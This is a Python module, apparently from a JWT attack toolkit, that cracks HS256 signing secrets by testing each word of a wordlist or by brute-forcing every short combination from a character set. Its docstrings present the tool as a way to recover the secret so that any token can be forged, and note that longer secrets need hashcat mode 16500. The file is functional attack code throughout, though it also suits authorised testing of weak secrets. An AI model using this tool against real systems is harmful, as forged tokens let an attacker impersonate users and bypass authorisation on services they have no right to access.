"""
weak_secret.py — tries to recover the HS256 signing secret, either from a
wordlist or by brute-forcing a small character set/length space. This is
the single highest-value JWT attack in practice: once the secret is known,
EVERY security property of the token (who you are, what you're allowed to
do) is gone — you can forge anything.
"""

import itertools
from core.encoder import verify_hs256


def crack_with_wordlist(token: str, wordlist: list) -> str | None:
    for candidate in wordlist:
        candidate = candidate.strip()
        if candidate and verify_hs256(token, candidate):
            return candidate
    return None


def crack_with_bruteforce(token: str, charset: str = "abcdefghijklmnopqrstuvwxyz0123456789",
                           max_length: int = 4) -> str | None:
    """
    Brute forces every combination up to max_length. This is intentionally
    capped low by default (4 chars = ~1.7M combos with a 36-char set) —
    real brute forcing of longer secrets takes dedicated tools (hashcat
    mode 16500) with GPU acceleration; this is here to demonstrate the
    technique and genuinely work for toy-weak secrets, not to replace
    hashcat for a real engagement.
    """
    for length in range(1, max_length + 1):
        for combo in itertools.product(charset, repeat=length):
            candidate = "".join(combo)
            if verify_hs256(token, candidate):
                return candidate
    return None


def load_wordlist(path: str) -> list:
    with open(path) as f:
        return [line.strip() for line in f if line.strip()]
